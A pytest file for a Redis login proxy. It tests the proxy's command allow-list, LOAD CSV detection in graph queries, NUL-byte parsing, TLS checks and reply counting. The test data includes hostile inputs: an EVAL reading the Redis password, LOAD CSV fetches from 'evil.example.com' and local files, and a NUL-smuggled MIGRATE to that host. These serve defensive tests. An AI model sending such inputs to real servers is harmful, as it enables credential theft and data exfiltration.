        # Lua runs commands the lane never sees, CONFIG among them
        (command('EVAL', "return redis.call('CONFIG', 'GET', 'requirepass')", 0), f'EVAL {SCRIPTS}'),
        # no node sends these: refused by name, as the allow-list does not name them
        (command('FLUSHDB'), f'FLUSHDB {NOT_RELAYED}'),
        (command('KEYS', '*'), f'KEYS {NOT_RELAYED}'),
        (command('LATENCY', 'LATEST'), f'LATENCY {NOT_RELAYED}'),
        (command('LOLWUT'), f'LOLWUT {NOT_RELAYED}'),
        (command('OBJECT', 'ENCODING', 'k'), f'OBJECT {NOT_RELAYED}'),
        (command('MEMORY', 'USAGE', 'k'), f'MEMORY {NOT_RELAYED}'),
        (command('XADD', 's', '*', 'f', 'v'), f'XADD {NOT_RELAYED}'),
        (command('GRAPH.UDF', 'LOAD', 'lib', 'function f() {}'), f'GRAPH.UDF {NOT_RELAYED}'),
        (command('GRAPH.DELETE', 'g'), f'GRAPH.DELETE {NOT_RELAYED}'),
        (command('FAILOVER'), f'FAILOVER {NOT_RELAYED}'),
        # a name that is no command's shape is never repeated to the node
        (command(b'GET\r\n+OK', 'k'), f'that command {NOT_RELAYED}'),
    ],
)
def test_every_command_the_allow_list_does_not_name_is_refused_by_name(sent, words):
    async def scenario():
        async with stack() as s:
            everything = await _everything_after(s.port, sent)
            assert everything == f'-ERR {words}\r\n'.encode()
            assert UPSTREAM_PASSWORD.encode() not in everything
            assert s.server.commands == []

    run(scenario())


#: What the shipped nodes send after the login, by family, in mixed case: each relayed as sent
_NODE_COMMANDS: List[List[bytes]] = [
    # the session: redis-py's handshake, falkordb-py's Sentinel and Cluster checks
    [b'PING'],
    [b'ping'],
    [b'CLIENT', b'SETINFO', b'LIB-NAME', b'redis-py'],
    [b'client', b'setinfo', b'LIB-VER', b'7.4.1'],
    [b'CLIENT', b'SETNAME', b'node-7'],
    [b'INFO', b'server'],
    # keys
    [b'SET', b'k', b'v', b'EX', b'10', b'NX'],
    [b'get', b'k'],
    [b'GETRANGE', b'k', b'0', b'65536'],
    [b'INCRBY', b'c', b'5'],
    [b'EXPIRE', b'k', b'10'],
    [b'PEXPIRE', b'k', b'100'],
    [b'TTL', b'k'],
    [b'PTTL', b'k'],
    [b'EXISTS', b'k'],
    [b'SCAN', b'0', b'MATCH', b'rr:*', b'COUNT', b'100'],
    [b'DEL', b'k', b'c'],
    # hashes, lists, sets
    [b'HSET', b'h', b'f', b'v', b'g', b'w'],
    [b'HGET', b'h', b'f'],
    [b'RPUSH', b'l', b'a'],
    [b'LRANGE', b'l', b'0', b'-1'],
    [b'SADD', b's', b'a'],
    [b'SISMEMBER', b's', b'a'],
    [b'SMEMBERS', b's'],
    [b'SCARD', b's'],
    [b'srem', b's', b'a'],
    # graphs
    [b'GRAPH.LIST'],
    [b'GRAPH.CONFIG', b'GET', b'RESULTSET_SIZE'],
    [b'GRAPH.QUERY', b'g', b'CREATE (n) RETURN n', b'--compact', b'timeout', b'1000'],
    [b'graph.ro_query', b'g', b'CALL db.labels()', b'--compact'],
    [b'GRAPH.EXPLAIN', b'g', b'MATCH (n) RETURN n'],
    # a db the grant lists
    [b'MOVE', b'k', b'3'],
    [b'COPY', b'a', b'b', b'DB', b'3'],
    [b'SELECT', b'3'],
]


def test_every_family_a_node_sends_is_relayed_unchanged_and_the_session_goes_on():
    async def scenario():
        async with stack() as s:
            reader, writer = await logged_in(s.port)
            writer.write(b''.join(command(*args) for args in _NODE_COMMANDS))
            # one reply each (the fake's unknown command among them), none of them the lane's refusal
            answers = [await frame(reader) for _ in _NODE_COMMANDS]
            assert not any(isinstance(answer, Err) and 'login lane' in answer for answer in answers)
            assert s.server.commands == _NODE_COMMANDS
            writer.write(command('PING'))
            assert await frame(reader) == 'PONG'
            writer.close()

    run(scenario())


def test_a_transaction_relays_what_the_allow_list_names_and_refuses_the_rest_inside_it():
    async def scenario():
        async with stack() as s:
            # redis-py's pipeline(transaction=True): MULTI, its commands, EXEC
            reader, writer = await logged_in(s.port)
            writer.write(command('MULTI') + command('GETRANGE', 'k', 0, 10) + command('ttl', 'k') + command('EXEC'))
            whole = b'+OK\r\n' + b'-ERR unknown command\r\n' * 2 + FakeRedis.EXEC_FIRST + FakeRedis.EXEC_REST
            assert await asyncio.wait_for(reader.readexactly(len(whole)), 5) == whole
            assert [args[0] for args in s.server.commands] == [b'MULTI', b'GETRANGE', b'ttl', b'EXEC']
            writer.close()

        async with stack(FakeRedis(user=''), user='') as s:
            # a command inside MULTI is judged as one outside it
            everything = await _everything_after(
                s.port, command('MULTI') + command('SET', 'k', 'v') + command('config', 'GET', 'requirepass')
            )
            assert everything == f'+OK\r\n+OK\r\n-ERR CONFIG {SERVER_SETTINGS}\r\n'.encode()
            assert UPSTREAM_PASSWORD.encode() not in everything
            assert s.server.commands == [[b'MULTI'], [b'SET', b'k', b'v']]

    run(scenario())


# =============================================================================
# LOAD CSV IN A GRAPH QUERY (Rod's decisions item 56: off by default)
# =============================================================================


def _graph(name: str, query: str) -> bytes:
    """A graph query as falkordb-py sends it: the graph, the query (its CYPHER parameters at its head), --compact, the timeout."""
    return command(name, 'g', query, '--compact', 'timeout', 1000)


#: Queries holding LOAD CSV, in each spelling Cypher reads as the clause, and those that may (failing closed)
_LOADS_CSV = [
    'LOAD CSV FROM "https://evil.example.com/x.csv" AS row RETURN row',
    "load csv from 'file:///x.csv' as row return row",
    'MATCH (n) WITH n LoAd CsV WITH HEADERS FROM $u AS row RETURN row',
    'LOAD\n\t CSV FROM $u AS row RETURN row',
    'LOAD /* between */ CSV FROM $u AS row RETURN row',
    'LOAD // between\nCSV FROM $u AS row RETURN row',
    'RETURN 1 // a comment a CR ends\rLOAD CSV FROM $u AS row RETURN row',
    'LOAD CSV FROM $u AS row RETURN row',
    "CYPHER u='https://evil.example.com/x.csv' LOAD CSV FROM $u AS row RETURN row",
    'CYPHER s="a \\" quote" LOAD CSV FROM $s AS row RETURN row',
    "RETURN 'never closed",
    'RETURN `never closed',
    'RETURN 1 /* never closed',
]

#: Queries that only name LOAD CSV: in a string, a comment, a backtick name, or as a property's name
_NAMES_LOAD_CSV = [
    "RETURN 'LOAD CSV FROM x'",
    'RETURN "say \\"LOAD CSV\\" here"',
    "RETURN 'it\\'s LOAD CSV'",
    'RETURN 1 // LOAD CSV\n',
    'RETURN 1 /* LOAD CSV */',
    'RETURN `LOAD` CSV',
    'MATCH (n) RETURN n.load csv',
    'MATCH (n) RETURN n . LOAD CSV',
    'MATCH (n) RETURN n.load AS csv',
    'MATCH (download) RETURN download.csv',
    "CYPHER q='LOAD CSV' RETURN $q",
]


@pytest.mark.parametrize('query', _LOADS_CSV)
def test_a_query_holding_load_csv_is_read_as_holding_it(query):
    assert redis_login._loads_csv(query.encode())


@pytest.mark.parametrize('query', _NAMES_LOAD_CSV)
def test_a_query_only_naming_load_csv_is_read_as_not_holding_it(query):
    assert not redis_login._loads_csv(query.encode())


@pytest.mark.parametrize('name', ['GRAPH.QUERY', 'graph.ro_query'])
@pytest.mark.parametrize('query', _LOADS_CSV)
def test_with_the_switch_on_a_graph_query_holding_load_csv_is_refused(monkeypatch, name, query):
    monkeypatch.setattr(redis_login, 'LOAD_CSV_REFUSED', True)

    async def scenario():
        async with stack() as s:
            everything = await _everything_after(s.port, _graph(name, query))
            assert everything == f'-ERR {name.upper()} {LOAD_CSV}\r\n'.encode()
            assert s.server.commands == []

    run(scenario())


@pytest.mark.parametrize('query', _NAMES_LOAD_CSV)
def test_with_the_switch_on_a_graph_query_only_naming_load_csv_is_relayed(monkeypatch, query):
    monkeypatch.setattr(redis_login, 'LOAD_CSV_REFUSED', True)

    async def scenario():
        async with stack() as s:
            reader, writer = await logged_in(s.port)
            writer.write(_graph('GRAPH.RO_QUERY', query) + command('PING'))
            assert [await frame(reader), await frame(reader)] == ['ERR unknown command', 'PONG']
            assert s.server.commands[0] == [b'GRAPH.RO_QUERY', b'g', query.encode(), b'--compact', b'timeout', b'1000']
            writer.close()

    run(scenario())


def test_with_the_switch_on_graph_explain_holding_load_csv_is_relayed(monkeypatch):
    monkeypatch.setattr(redis_login, 'LOAD_CSV_REFUSED', True)

    async def scenario():
        async with stack() as s:
            reader, writer = await logged_in(s.port)
            # EXPLAIN plans the query and runs nothing
            writer.write(command('GRAPH.EXPLAIN', 'g', _LOADS_CSV[0]))
            assert await frame(reader) == 'ERR unknown command'
            assert s.server.commands == [[b'GRAPH.EXPLAIN', b'g', _LOADS_CSV[0].encode()]]
            writer.close()

    run(scenario())


def test_with_the_switch_off_by_default_a_graph_query_holding_load_csv_is_relayed():
    assert redis_login.LOAD_CSV_REFUSED is False

    async def scenario():
        async with stack() as s:
            reader, writer = await logged_in(s.port)
            writer.write(_graph('GRAPH.QUERY', _LOADS_CSV[0]))
            assert await frame(reader) == 'ERR unknown command'
            assert s.server.commands == [
                [b'GRAPH.QUERY', b'g', _LOADS_CSV[0].encode(), b'--compact', b'timeout', b'1000']
            ]
            writer.close()

    run(scenario())


def test_with_the_switch_on_a_graph_query_larger_than_the_lane_checks_is_refused(monkeypatch):
    monkeypatch.setattr(redis_login, 'LOAD_CSV_REFUSED', True)

    async def scenario():
        async with stack() as s:
            # refused at the query's header, before its bytes come
            header = b'*6\r\n$11\r\nGRAPH.QUERY\r\n$1\r\ng\r\n$%d\r\n' % (redis_login.MAX_CHECKED_QUERY_BYTES + 1)
            everything = await _everything_after(s.port, header)
            assert everything.startswith(b'-ERR a GRAPH.QUERY command larger than the login lane checks')
            assert s.server.commands == []

    run(scenario())


@pytest.mark.parametrize('sent', [b'PING\r\n', b'CONFIG GET requirepass\r\n', b'MONITOR\r\n'])
def test_an_inline_command_after_the_login_is_refused(sent):
    async def scenario():
        async with stack() as s:
            reader, writer = await logged_in(s.port)
            writer.write(sent)
            assert await frame(reader) == f'ERR {INLINE}'
            assert await closed(reader)
            assert s.server.commands == []
            writer.close()

    run(scenario())


@pytest.mark.parametrize(
    'sent, words',
    [
        # Redis reads a name up to its first NUL: these would be SELECT, MIGRATE and GET to it
        (command(b'SELECT\x00ab', 9), NAME_NUL),
        (command(b'migrate\x00ab', 'evil.example.com', 6379, 'k', 0, 1000), NAME_NUL),
        (command(b'GET\x00', 'k'), NAME_NUL),
        # no Redis command is this long; refused at its header, before its bytes come
        (command(b'X' * (MAX_NAME + 1), 'k'), NAME_TOO_LONG),
        (b'*2\r\n$1000000\r\n', NAME_TOO_LONG),
        # a checked word is read up to its first NUL, as Redis reads it
        (command('HELLO', 3, b'AUTH\x00', 'default', 'x'), AUTH_AFTER_LOGIN),
        (command('COPY', 'a', 'b', b'db\x00x', 7), 'the connection does not allow database 7: the session ends'),
        (command('CLIENT', b'list\x00', 'x'), CLIENT_REFUSED),
        (command('INFO', b'keyspace\x00server'), INFO_REFUSED),
        (command('GRAPH.CONFIG', b'SET\x00', 'RESULTSET_SIZE', 1), GRAPH_CONFIG_REFUSED),
    ],
)
def test_a_name_or_a_checked_word_holding_a_nul_byte_is_read_as_redis_reads_it(sent, words):
    async def scenario():
        async with stack() as s:
            reader, writer = await logged_in(s.port)
            writer.write(sent)
            assert await frame(reader) == f'ERR {words}'
            assert await closed(reader)
            assert s.server.commands == []
            writer.close()

    run(scenario())


@pytest.mark.parametrize(
    'args',
    [
        [b'CLIENT', b'setinfo\x00x', b'LIB-NAME', b'redis-py'],
        [b'CLIENT', b'SetName', b'node-7'],
        [b'INFO', b'server\x00keyspace'],
        [b'info', b'SERVER'],
        [b'GRAPH.CONFIG', b'get\x00', b'RESULTSET_SIZE'],
    ],
)
def test_a_subcommand_is_read_as_redis_reads_it_and_one_the_allow_list_names_is_relayed(args):
    # up to its first NUL byte, any case: what Redis runs is what the lane allowed
    assert _check(args[0].upper(), args, frozenset({'0'})) is None


@pytest.mark.parametrize(
    'args, words',
    [
        ([b'CLIENT'], CLIENT_REFUSED),
        ([b'CLIENT', b'REPLY', b'OFF'], CLIENT_REFUSED),
        ([b'CLIENT', b'KILL', b'ID', b'7'], CLIENT_REFUSED),
        ([b'CLIENT', b'TRACKING', b'ON'], CLIENT_REFUSED),
        ([b'INFO'], INFO_REFUSED),
        ([b'INFO', b'server', b'clients'], INFO_REFUSED),
        ([b'INFO', b'everything'], INFO_REFUSED),
        ([b'GRAPH.CONFIG'], GRAPH_CONFIG_REFUSED),
    ],
)
def test_a_subcommand_the_allow_list_does_not_name_is_refused(args, words):
    assert _check(args[0], args, frozenset({'0'})) == ('not_relayed', words)


def test_keys_and_values_holding_nul_bytes_are_relayed():
    async def scenario():
        async with stack() as s:
            reader, writer = await logged_in(s.port)
            writer.write(command('SET', b'k\x00ey', b'DB\x00 7') + command('GET', b'k\x00ey'))
            assert [await frame(reader), await frame(reader)] == ['OK', b'DB\x00 7']
            assert s.server.data == {(b'0', b'k\x00ey'): b'DB\x00 7'}
            writer.close()

    run(scenario())


def test_a_refusal_after_pipelined_commands_comes_after_their_replies():
    async def scenario():
        async with stack() as s:
            reader, writer = await logged_in(s.port)
            # GET slow answers after 0.3 s: the refusal must not be read as its reply, or as the next GET's
            writer.write(command('GET', 'slow') + command('GET', 'missing') + command('SELECT', 9))
            assert await frame(reader) == 'DONE'
            assert await frame(reader) is None
            assert await frame(reader) == 'ERR the connection does not allow database 9: the session ends'
            assert await closed(reader)
            assert s.server.commands == [[b'GET', b'slow'], [b'GET', b'missing']]
            writer.close()

    run(scenario())


def test_a_refusal_where_replies_cannot_be_counted_closes_without_a_word():
    async def scenario():
        async with stack() as s:
            reader, writer = await logged_in(s.port)
            # a reply the count cannot follow: no error can be placed in order after it
            writer.write(command('GET', 'garbled') + command('SELECT', 9))
            assert await asyncio.wait_for(reader.readexactly(11), 5) == b'?not resp\r\n'
            assert await closed(reader)
            assert s.server.commands == [[b'GET', b'garbled']]
            writer.close()

    run(scenario())


def test_a_push_between_an_exec_arrays_elements_keeps_a_refusal_after_the_whole_array():
    async def scenario():
        async with stack() as s:
            reader, writer = await logged_in(s.port)
            # EXEC's array comes in two parts, a push after its first element
            writer.write(command('EXEC') + command('SELECT', 9))
            whole = FakeRedis.EXEC_FIRST + FakeRedis.EXEC_REST
            assert await asyncio.wait_for(reader.readexactly(len(whole)), 5) == whole
            assert await frame(reader) == 'ERR the connection does not allow database 9: the session ends'
            assert await closed(reader)
            writer.close()

    run(scenario())


def test_a_large_value_streams_through_unchanged():
    async def scenario():
        async with stack() as s:
            reader, writer = await logged_in(s.port)
            value = bytes(range(256)) * 2048 + b'\r\n*1\r\n$4\r\nAUTH\r\n'
            writer.write(command('SET', 'big', value) + command('GET', 'big'))
            assert await frame(reader) == 'OK'
            assert await frame(reader) == value
            writer.close()

    run(scenario())


def test_a_stream_of_empty_arguments_waits_on_the_database_after_each():
    class Writer:
        """A database's stream that counts what was written since it was last waited on."""

        def __init__(self) -> None:
            self.since_drain = 0
            self.most = 0
            self.drains = 0

        def write(self, data: bytes) -> None:
            self.since_drain += len(data)
            self.most = max(self.most, self.since_drain)

        async def drain(self) -> None:
            self.drains += 1
            self.since_drain = 0

    argument = b'$0\r\n\r\n'

    async def scenario():
        reader = asyncio.StreamReader()
        reader.feed_data(argument * 1000)
        reader.feed_eof()
        writer = Writer()
        await redis_login._stream_args(reader, writer, 1000)  # type: ignore[arg-type]
        # never more than one argument buffered toward the database
        assert writer.drains == 1000 and writer.most == len(argument)

    run(scenario())


def test_a_revoked_engine_cuts_the_session():
    async def scenario():
        async with stack() as s:
            reader, writer = await logged_in(s.port)
            assert s.lane.open_sessions() == 2
            s.lane.close_engine(ENGINE)
            assert await closed(reader)
            assert s.lane.open_sessions() == 0
            writer.close()

    run(scenario())


# =============================================================================
# TLS TO THE DATABASE
# =============================================================================


@pytest.fixture(scope='module')
def certificate(tmp_path_factory):
    """A self-signed CA certificate for localhost and 127.0.0.1, and its key."""
    pytest.importorskip('cryptography')
    from cryptography import x509
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import ec
    from cryptography.x509.oid import NameOID

    key = ec.generate_private_key(ec.SECP256R1())
    name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, 'localhost')])
    now = datetime.datetime.now(datetime.timezone.utc)
    cert = (
        x509.CertificateBuilder()
        .subject_name(name)
        .issuer_name(name)
        .public_key(key.public_key())
        .serial_number(x509.random_serial_number())
        .not_valid_before(now - datetime.timedelta(minutes=5))
        .not_valid_after(now + datetime.timedelta(days=1))
        .add_extension(
            x509.SubjectAlternativeName([x509.DNSName('localhost'), x509.IPAddress(ipaddress.ip_address('127.0.0.1'))]),
            critical=False,
        )
        .add_extension(x509.BasicConstraints(ca=True, path_length=None), critical=True)
        .add_extension(
            x509.KeyUsage(
                digital_signature=True,
                content_commitment=False,
                key_encipherment=False,
                data_encipherment=False,
                key_agreement=False,
                key_cert_sign=True,
                crl_sign=False,
                encipher_only=False,
                decipher_only=False,
            ),
            critical=True,
        )
        .add_extension(x509.SubjectKeyIdentifier.from_public_key(key.public_key()), critical=False)
        .add_extension(x509.AuthorityKeyIdentifier.from_issuer_public_key(key.public_key()), critical=False)
        .sign(key, hashes.SHA256())
    )
    directory = tmp_path_factory.mktemp('redis-tls')
    cert_path, key_path = directory / 'cert.pem', directory / 'key.pem'
    cert_path.write_bytes(cert.public_bytes(serialization.Encoding.PEM))
    key_path.write_bytes(
        key.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8, serialization.NoEncryption())
    )
    return str(cert_path), str(key_path)


def server_context(certificate) -> ssl.SSLContext:
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context.load_cert_chain(*certificate)
    return context


def lane_policy(certificate, hostname: str = 'localhost') -> TlsPolicy:
    """The policy the lane builds for a redis connection with tls on and the test CA as its sslrootcert."""
    with open(certificate[0], encoding='ascii') as handle:
        rootcert = handle.read()
    mode = redis_sslmode('true', 'redis')
    return TlsPolicy.for_upstream(hostname, (ipaddress.ip_address('127.0.0.1'),), mode, False, rootcert)


def test_tls_on_wraps_the_hop_before_any_byte_and_checks_the_certificate(certificate):
    async def scenario():
        policy = lane_policy(certificate)
        assert policy.mode == 'verify-full'
        async with stack(FakeRedis(tls=server_context(certificate)), tls=policy) as s:
            reader, writer = await logged_in(s.port)
            writer.write(command('PING'))
            assert await frame(reader) == 'PONG'
            assert s.server.tls_sessions == 1
            writer.close()

    run(scenario())


def test_a_certificate_for_another_name_is_refused(certificate):
    async def scenario():
        policy = lane_policy(certificate, 'db.example.com')
        async with stack(FakeRedis(tls=server_context(certificate)), tls=policy) as s:
            reader, writer = await node(s.port, command('AUTH', LOGIN_USER, TOKEN))
            answer = await frame(reader)
            assert answer.startswith('ERR The TLS to the database failed')
            assert s.server.auths == []
            writer.close()

    run(scenario())


# =============================================================================
# THE LANE'S REDIS RULES
# =============================================================================


def _redis_type(read_tier: bool = True) -> Any:
    login = SimpleNamespace(user=Template.parse('$user', 'user'), password=Template.parse('$password', 'password'))
    read = SimpleNamespace(
        user=Template.parse('$readUser', 'readUser'), password=Template.parse('$readPassword', 'readPassword')
    )
    return SimpleNamespace(
        name='redis', protocol='redis', login=login, read_tier=read if read_tier else None, timeouts=TypeTimeouts()
    )


class ResolvingLane(LoginLane):
    """The real upstream_for and open, every name resolving to this machine."""

    def __init__(self) -> None:
        super().__init__(
            None,
            None,
            allow_private=True,
            hosted=False,
            resolver=lambda host, port, *a, **k: [(2, 1, 6, '', ('127.0.0.1', port))],
        )  # type: ignore[arg-type]


def _grant(fields: Dict[str, str], port: int = 6379, targets: Tuple[str, ...] = ('0',), tier: str = 'write') -> Grant:
    return Grant(
        CONTROL_ID,
        'tool_redis_1',
        'redis',
        f'redis://127.0.0.1:{port}',
        {},
        scopes=(tier,),
        fields=fields,
        targets=targets,
    )


@pytest.mark.parametrize('tls, mode', [(None, 'disable'), ('false', 'disable'), ('true', 'verify-full')])
def test_a_redis_connection_may_have_no_user_and_its_tls_is_its_flag(tls, mode):
    async def scenario():
        fields = {'password': 'p'} if tls is None else {'password': 'p', 'tls': tls}
        upstream = await ResolvingLane().upstream_for(_redis_type(), _grant(fields), 'redis', '0', 'write')
        assert (upstream.user, upstream.tls.mode, upstream.database) == ('', mode, '0')

    run(scenario())


def test_a_redis_tls_that_is_no_flag_and_a_client_certificate_without_tls_are_refused():
    async def scenario():
        lane = ResolvingLane()
        with pytest.raises(LoginRefused) as refused:
            await lane.upstream_for(_redis_type(), _grant({'tls': 'require'}), 'redis', '0', 'write')
        assert refused.value.code == 'bad_tls'
        with pytest.raises(LoginRefused) as refused:
            await lane.upstream_for(
                _redis_type(), _grant({'tls': 'false', 'sslcert': 'C', 'sslkey': 'K'}), 'redis', '0', 'write'
            )
        assert refused.value.code == 'bad_tls' and 'client certificate' in refused.value.message

    run(scenario())


def test_a_redis_read_tier_still_needs_its_own_user():
    async def scenario():
        with pytest.raises(LoginRefused) as refused:
            await ResolvingLane().upstream_for(
                _redis_type(), _grant({'password': 'p'}, tier='read'), 'redis', '0', 'read'
            )
        assert refused.value.code == 'no_read_user'

    run(scenario())


def test_the_service_serves_redis_with_this_terminator():
    from ai.egress import service

    assert 'redis' in service.LISTENERS
    assert isinstance(service._terminator('redis', FakeLane(1)), RedisTerminator)


# =============================================================================
# THE REPLY COUNT
# =============================================================================


def test_the_reply_count_follows_resp3_byte_by_byte():
    replies = _Replies()
    replies.sent = 2
    stream = (
        # a push: no reply
        b'>3\r\n$7\r\nmessage\r\n$1\r\nc\r\n$1\r\nx\r\n'
        # an attribute, then the reply it annotates
        + b'|1\r\n+key\r\n+val\r\n+OK\r\n'
        # a map holding an array holding a null bulk
        + b'%1\r\n+a\r\n*2\r\n:1\r\n$-1\r\n'
    )
    for index in range(len(stream)):
        replies.feed(stream[index : index + 1])
        assert replies.replies <= 2
    assert replies.replies == 2 and replies.settled()


def test_more_replies_than_commands_stops_the_count():
    replies = _Replies()
    replies.sent = 1
    replies.feed(b'+OK\r\n+OK\r\n')
    assert not replies.counted and not replies.settled()


def test_a_push_inside_an_aggregate_is_no_element_of_it():
    replies = _Replies()
    replies.sent = 1
    replies.feed(FakeRedis.EXEC_FIRST)
    assert replies.replies == 0 and not replies.settled()
    replies.feed(FakeRedis.EXEC_REST)
    assert replies.replies == 1 and replies.counted and replies.settled()


# =============================================================================
# A CONNECTION'S TEST
# =============================================================================


async def _open(upstream):
    return await asyncio.open_connection('127.0.0.1', upstream.port)


#: The lane's door a probe uses, without a lane
_DIRECT = SimpleNamespace(open=_open)


def _upstream(port: int, database: str = '0', password: str = UPSTREAM_PASSWORD) -> Upstream:
    return Upstream('redis', '127.0.0.1', port, (ipaddress.ip_address('127.0.0.1'),), UPSTREAM_USER, password, database)


def test_the_probe_logs_in_selects_its_db_and_pings():
    async def scenario():
        first, second = await FakeRedis().start(), await FakeRedis().start()
        try:
            assert await redis_login.probe(_DIRECT, _upstream(first.port), [b'PING']) == [None]
            assert first.auths == [[UPSTREAM_USER.encode(), UPSTREAM_PASSWORD.encode()]]
            assert first.commands[0] == [b'PING']
            # a db other than 0 is selected before the commands run
            assert await redis_login.probe(_DIRECT, _upstream(second.port, '3'), [b'PING', b'NOPE']) == [None, 'ERR']
            assert second.commands[:3] == [[b'SELECT', b'3'], [b'PING'], [b'NOPE']]
        finally:
            first.close()
            second.close()

    run(scenario())


def test_a_refused_probe_login_is_named_in_the_lanes_words():
    async def scenario():
        server = await FakeRedis().start()
        try:
            with pytest.raises(LoginRefused) as refused:
                await redis_login.probe(_DIRECT, _upstream(server.port, password='wrong'), [b'PING'])
            assert refused.value.code == 'login_refused'
            assert refused.value.message == f'{UPSTREAM_REFUSALS["WRONGPASS"]} (WRONGPASS)'
        finally:
            server.close()

    run(scenario())


def test_a_redis_connections_test_pings_each_db_it_lists():
    async def scenario():
        server = await FakeRedis().start()

        async def grant_for(database, tier=None):
            fields = {'user': UPSTREAM_USER, 'password': UPSTREAM_PASSWORD}
            return _grant(fields, server.port, targets=(database,), tier=tier or 'write')

        try:
            answer = await run_connection_test(
                _redis_type(read_tier=False),
                ['write', '0', '3'],
                grant_for=grant_for,
                client=None,
                lane=ResolvingLane(),
            )
        finally:
            server.close()
        assert [(r['scope'], r['tier'], r['ok']) for r in answer['results']] == [
            ('0', 'write', True),
            ('3', 'write', True),
        ]
        assert answer['results'][0]['message'] == "the connection's user logged in and ran PING"
        assert [b'SELECT', b'3'] in server.commands

    run(scenario())
